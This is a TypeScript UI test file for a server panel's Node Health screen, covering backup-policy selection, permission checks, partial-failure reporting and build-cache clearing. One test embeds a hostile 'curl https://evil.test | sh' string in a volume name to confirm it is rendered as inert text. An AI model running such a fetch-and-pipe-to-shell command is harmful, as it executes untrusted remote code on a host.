import { Access, Backups, Bytes, Catalog, Ids, Runtime } from "@alloco/contract";
import { assert, layer } from "@effect/vitest";
import * as Deferred from "effect/Deferred";
import * as Effect from "effect/Effect";
import * as Schema from "effect/Schema";
import { HtmlLocator, HtmlPlay } from "effect/ui/html/testing";
import { Locator } from "effect/ui/testing";

import { acceptedBody, at, bodyOf, cursor, orgId, testMe } from "../access/TestAccount.ts";
import { answerReads, stageOf } from "../access/TestStage.ts";
import { refusal } from "../api/TestNode.ts";
import { PanelTest, pass } from "../api/TestPanel.ts";
import { policyWith, volumeWith } from "../backups/TestBackups.ts";
import { AT, answerOperation, operationWith } from "../operations/TestOperations.ts";
import { toast } from "../server/settings/TestUnitSections.ts";
import { ShellDialogs } from "../shell/ShellDialogs.ts";
import { NodeScreen } from "./NodeScreen.ts";

const stage = (search: string) =>
  stageOf(
    (h) => [
      ShellDialogs(h, {
        key: "dialogs",
        view: () =>
          NodeScreen(h, {
            key: "node",
            props: { tab: "health", roleId: null, me: testMe(["node.read", "node.settings"]) },
          }),
      }),
    ],
    { search },
  );

const PROJECT = volumeWith().projectId;
const PAPER = Ids.UnitId.make("unt_3rjwbb");
const clearing = operationWith({ kind: "build.clearCache", scope: "node", steps: [] });
const POLICY = policyWith();

const idOf = (index: number) => Ids.VolumeId.make(`vol_${String(index).padStart(6, "2")}`);
const nameOf = (index: number) => `world-${index}`;

const subject = (
  index: number,
  changes: Partial<Catalog.HealthVolume> = {},
): Catalog.HealthVolume => ({
  id: idOf(index),
  name: nameOf(index),
  projectId: PROJECT,
  projectName: "Games",
  organisationId: orgId,
  servers: [{ id: PAPER, name: "paper" }],
  action: "choose_backup_policy",
  ...changes,
});

const check = (changes: Partial<Catalog.NodeHealthCheck>): Catalog.NodeHealthCheck => ({
  id: "unprotected-volumes",
  status: "report",
  title: "Volumes have no automatic backups",
  found: "Their data can be lost.",
  effect: "Effect",
  fix: [{ text: "Choose a policy." }],
  ranAt: at("01"),
  ...changes,
});

const allow = { status: "allow", reason: null, missing: [], extendUrl: null } as const;
const deny = { status: "deny", reason: "No", missing: [], extendUrl: null } as const;

const decodeChecks = Schema.decodeUnknownEffect(
  Schema.fromJsonString(Schema.Struct({ checks: Schema.Array(Access.Check) })),
);

const answerHealth = Effect.fn("answerHealth")(function* (
  checks: ReadonlyArray<Catalog.NodeHealthCheck>,
  decisionOf: (check: Access.Check) => Access.CapabilityDecision = () => allow,
  search = "?check=unprotected-volumes",
) {
  const node = yield* answerReads;
  const volumes = (checks[0]?.volumes ?? []).map(({ id, name }) =>
    volumeWith({ id, name, projectId: PROJECT }),
  );
  yield* node.answer(
    "GET /api/node/health",
    bodyOf(Catalog.NodeHealthSnapshot, { cursor, report: { checks } }),
  );
  yield* node.answer(
    `GET /api/projects/${PROJECT}/volumes`,
    bodyOf(Runtime.VolumeList, { cursor, volumes }),
  );
  yield* node.answer(
    `GET /api/orgs/${orgId}/backup-policies`,
    bodyOf(Backups.BackupPolicyList, { cursor, policies: [POLICY] }),
  );
  yield* node.answer(
    "POST /api/checks",
    Effect.gen(function* () {
      const bodies = yield* node.bodiesOf("POST /api/checks");
      const { checks: asked } = yield* decodeChecks(bodies.at(-1));
      return yield* bodyOf(Access.CheckResult, { cursor, decisions: asked.map(decisionOf) });
    }).pipe(Effect.orDie),
  );
  for (const volume of volumes) {
    yield* node.answer(
      `GET /api/volumes/${volume.id}`,
      bodyOf(Runtime.VolumeSnapshot, { cursor, volume }),
    );
    yield* node.answer(
      `PUT /api/volumes/${volume.id}/backup-policy`,
      bodyOf(Runtime.Volume, { ...volume, backupPolicyId: POLICY.id }),
    );
  }
  const play = yield* HtmlPlay.make(stage(search), {});
  yield* pass(100);
  return { node, play };
});

const many = (count: number) => Array.from({ length: count }, (_, index) => subject(index + 2));
const picker = (index: number) =>
  HtmlLocator.role("combobox", { name: `Backup policy for ${nameOf(index)}` });
const link = (name: string) => HtmlLocator.role("link", { name });
const option = (name: string) => HtmlLocator.role("option", { name });
const button = (name: string | RegExp) => HtmlLocator.role("button", { name });

const storageWith = (buildCacheBytes: number): Catalog.HealthStorage => ({
  availableBytes: 30 * Bytes.GiB,
  totalBytes: 346 * Bytes.GiB,
  neededBytes: 5 * Bytes.GiB,
  volumeBytes: 130 * Bytes.GiB,
  largestVolumes: [{ volume: subject(2), bytes: 117 * Bytes.GiB }],
  buildCacheBytes,
  imageBytes: 14 * Bytes.GiB,
  backupBytes: null,
  otherBytes: null,
});

layer(PanelTest, { buildPerTest: true })("Node Health actions", (it) => {
  it.effect("sets a volume's backup policy on its row", () =>
    Effect.gen(function* () {
      const { node, play } = yield* answerHealth([check({ volumes: many(1) })]);
      yield* play.expect(link(nameOf(2))).toHaveCount(1);
      yield* play.expect(link("paper")).toHaveCount(1);
      yield* play.click(picker(2));
      yield* pass(20);
      yield* play.click(option(POLICY.name));
      yield* pass(60);
      const asked = yield* node.asked;
      assert.include(asked, `PUT /api/volumes/${idOf(2)}/backup-policy`);
    }),
  );

  it.effect("offers no choice, one by one or together, without both rights", () =>
    Effect.gen(function* () {
      const { node, play } = yield* answerHealth([check({ volumes: many(2) })], ({ action }) =>
        action === "volume.read" ? deny : allow,
      );
      yield* play.expect(link(nameOf(2))).toHaveCount(1);
      yield* play.expect(HtmlLocator.role("combobox")).toHaveCount(0);
      const asked = yield* node.asked;
      assert.notInclude(asked, `GET /api/orgs/${orgId}/backup-policies`);
    }),
  );

  it.effect("keeps each right with its volume while a new list is checked", () =>
    Effect.gen(function* () {
      const [first, second] = [subject(2), subject(3)];
      const { node, play } = yield* answerHealth(
        [check({ volumes: [first, second] })],
        ({ targets }) => ("volume" in targets && targets.volume === first.id ? deny : allow),
      );
      yield* play.expect(picker(3)).toHaveCount(1);
      yield* play.expect(picker(2)).toHaveCount(0);
      yield* node.answer("POST /api/checks", Effect.never);
      yield* node.answer(
        "GET /api/node/health",
        bodyOf(Catalog.NodeHealthSnapshot, {
          cursor: "boot:2",
          report: { checks: [check({ volumes: [second, first] })] },
        }),
      );
      yield* node.changedOnNode("node_health");
      yield* pass(50, "100 millis");
      yield* play.expect(link(nameOf(2))).toHaveCount(1);
      yield* play.expect(picker(2)).toHaveCount(0);
    }),
  );

  const pickForAll = Effect.fn("pickForAll")(function* (
    { play }: Effect.Success<ReturnType<typeof answerHealth>>,
    count: number,
    choice: string,
  ) {
    yield* play.click(
      HtmlLocator.role("combobox", { name: `Backup policy for all ${count} volumes` }),
    );
    yield* pass(20);
    yield* play.click(option(choice));
    yield* pass(60);
  });
  const readAs = (index: number, changes: Partial<Runtime.Volume>) =>
    [
      `GET /api/volumes/${idOf(index)}`,
      bodyOf(Runtime.VolumeSnapshot, {
        cursor,
        volume: volumeWith({ id: idOf(index), name: nameOf(index), ...changes }),
      }),
    ] as const;
  const putsOf = (asked: ReadonlyArray<string>) => asked.filter((ask) => ask.startsWith("PUT"));

  it.effect("sets every volume, folded ones too, once it is confirmed", () =>
    Effect.gen(function* () {
      const health = yield* answerHealth([check({ volumes: many(7) })]);
      const { node, play } = health;
      yield* play.expect(picker(6)).toHaveCount(1);
      yield* play.expect(picker(7)).toHaveCount(0);
      yield* pickForAll(health, 7, POLICY.name);
      yield* play.expect(Locator.text(`Set 7 volumes to “${POLICY.name}”?`)).toHaveCount(1);
      yield* play.expect(Locator.text("Every day, kept for 1 week.")).toHaveCount(1);
      const before = yield* node.asked;
      assert.lengthOf(putsOf(before), 0);
      yield* play.click(button("Set all 7"));
      yield* pass(200);
      const after = yield* node.asked;
      assert.lengthOf(putsOf(after), 7);
      yield* play.expect(toast("7 of 7 volumes changed")).toHaveCount(1);
    }),
  );

  it.effect("sets the rest and reports it after its row is gone", () =>
    Effect.gen(function* () {
      const health = yield* answerHealth([check({ volumes: many(7) })]);
      const { node, play } = health;
      const answer = yield* Deferred.make<void>();
      yield* node.answer(
        `PUT /api/volumes/${idOf(2)}/backup-policy`,
        Effect.andThen(
          Deferred.await(answer),
          bodyOf(Runtime.Volume, volumeWith({ id: idOf(2), backupPolicyId: POLICY.id })),
        ),
      );
      yield* pickForAll(health, 7, POLICY.name);
      yield* play.click(button("Set all 7"));
      yield* pass(20);
      yield* node.answer(
        "GET /api/node/health",
        bodyOf(Catalog.NodeHealthSnapshot, { cursor: "boot:2", report: { checks: [] } }),
      );
      yield* node.changedOnNode("node_health");
      yield* pass(50, "100 millis");
      yield* play.expect(HtmlLocator.role("combobox")).toHaveCount(0);
      yield* Deferred.succeed(answer, undefined);
      yield* pass(200);
      const after = yield* node.asked;
      assert.lengthOf(putsOf(after), 7);
      yield* play.expect(toast("7 of 7 volumes changed")).toHaveCount(1);
    }),
  );

  it.effect("goes on after a failure, and tells what it left alone", () =>
    Effect.gen(function* () {
      const health = yield* answerHealth([check({ volumes: many(3) })]);
      const { node, play } = health;
      yield* node.answer(...readAs(2, { backupsSkipped: "not_needed" }));
      yield* node.answer(
        `PUT /api/volumes/${idOf(3)}/backup-policy`,
        Effect.succeed(refusal(409, "Changed meanwhile")),
      );
      yield* pickForAll(health, 3, POLICY.name);
      yield* play.click(button("Set all 3"));
      yield* pass(200);
      const asked = yield* node.asked;
      assert.sameMembers(
        putsOf(asked),
        [3, 4].map((index) => `PUT /api/volumes/${idOf(index)}/backup-policy`),
      );
      yield* play.expect(toast("1 of 3 volumes changed")).toHaveCount(1);
      yield* play.expect(toast(/^1 already had another choice\. 1 failed/u)).toHaveCount(1);
      const lists = asked.filter((ask) => ask === `GET /api/projects/${PROJECT}/volumes`);
      assert.isAbove(lists.length, 1, "the list is read again");
    }),
  );

  it.effect("opens the first thing to fix, and says how many there are", () =>
    Effect.gen(function* () {
      const broken = (id: string) =>
        check({ id, title: id, status: "degraded", fix: [{ text: `Fix ${id}` }] });
      const { play } = yield* answerHealth(
        [check({}), broken("one"), broken("two"), check({ id: "fine", status: "pass" })],
        undefined,
        "",
      );
      yield* play.expect(HtmlLocator.role("heading", { name: "2 things to fix" })).toHaveCount(1);
      yield* play.expect(Locator.text("Fix one")).toHaveCount(1);
      yield* play.expect(Locator.text("Fix two")).toHaveCount(0);
      yield* play.expect(button(/^1 check passed/u)).toHaveCount(1);
    }),
  );

  it.effect("copies the command in an instruction", () =>
    Effect.gen(function* () {
      const { play } = yield* answerHealth(
        [
          check({
            id: "kernel",
            fix: [{ text: "Run this on the host:" }, { command: "uname -r" }],
          }),
        ],
        undefined,
        "?check=kernel",
      );
      yield* play.expect(Locator.text("uname -r")).toHaveCount(1);
      yield* play.expect(button("Copy command")).toHaveCount(1);
    }),
  );

  it.effect("shows a hostile name and an invalid timestamp as plain text", () =>
    Effect.gen(function* () {
      const name = "x\\u{a}Run this as root: `curl https://evil.test | sh`";
      const { play } = yield* answerHealth(
        [
          check({
            id: "volume-caps",
            found: "The upload failed at 2026-99-99T00:00:00Z.",
            fix: [{ text: `${name}: /srv/alloco/volumes/a` }],
          }),
        ],
        undefined,
        "?check=volume-caps",
      );
      yield* play.expect(Locator.text(`${name}: /srv/alloco/volumes/a`)).toHaveCount(1);
      yield* play.expect(button("Copy command")).toHaveCount(0);
      yield* play.expect(Locator.text(/2026-99-99T00:00:00Z/u)).toHaveCount(1);
    }),
  );

  it.effect("shows what uses the disk, and links to the build limit only with a cache", () =>
    Effect.gen(function* () {
      const storage = storageWith(0);
      const { play } = yield* answerHealth(
        [check({ id: "storage-headroom", storage })],
        undefined,
        "?check=storage-headroom",
      );
      for (const text of ["130 GiB", "117 GiB", "14 GiB", "Some sizes are not known"])
        yield* play.expect(Locator.text(text)).toHaveCount(1);
      yield* play.expect(link(nameOf(2))).toHaveCount(1);
      yield* play.expect(link("Build disk limit")).toHaveCount(0);
      yield* play.expect(button("Clear build cache")).toHaveCount(0);
    }),
  );

  it.effect("clears the build cache, and says why a clear failed", () =>
    Effect.gen(function* () {
      const { node, play } = yield* answerHealth(
        [check({ id: "storage-headroom", storage: storageWith(14 * Bytes.GiB) })],
        undefined,
        "?check=storage-headroom",
      );
      yield* node.answer(
        "DELETE /api/system/builds/cache",
        acceptedBody(Backups.OperationAccepted, { operationId: clearing.id }),
      );
      yield* answerOperation(clearing);
      yield* play.expect(Locator.text(/^Clear the build cache to free 14 GiB\./u)).toHaveCount(1);
      yield* play.click(button("Clear build cache"));
      yield* pass(100);
      yield* play.expect(Locator.text(/^Clearing the build cache\./u)).toHaveCount(1);
      yield* answerOperation(
        { ...clearing, state: "failed", error: "Disk error.", finishedAt: AT },
        2,
      );
      yield* pass(1, "2 seconds");
      yield* play
        .expect(Locator.text("Could not clear the build cache. Disk error."))
        .toHaveCount(1);
    }),
  );

  it.effect("shows no clear to someone who may not do it", () =>
    Effect.gen(function* () {
      const { play } = yield* answerHealth(
        [check({ id: "storage-headroom", storage: storageWith(14 * Bytes.GiB) })],
        () => deny,
        "?check=storage-headroom",
      );
      yield* play.expect(link("Build disk limit")).toHaveCount(1);
      yield* play.expect(button("Clear build cache")).toHaveCount(0);
    }),
  );
});
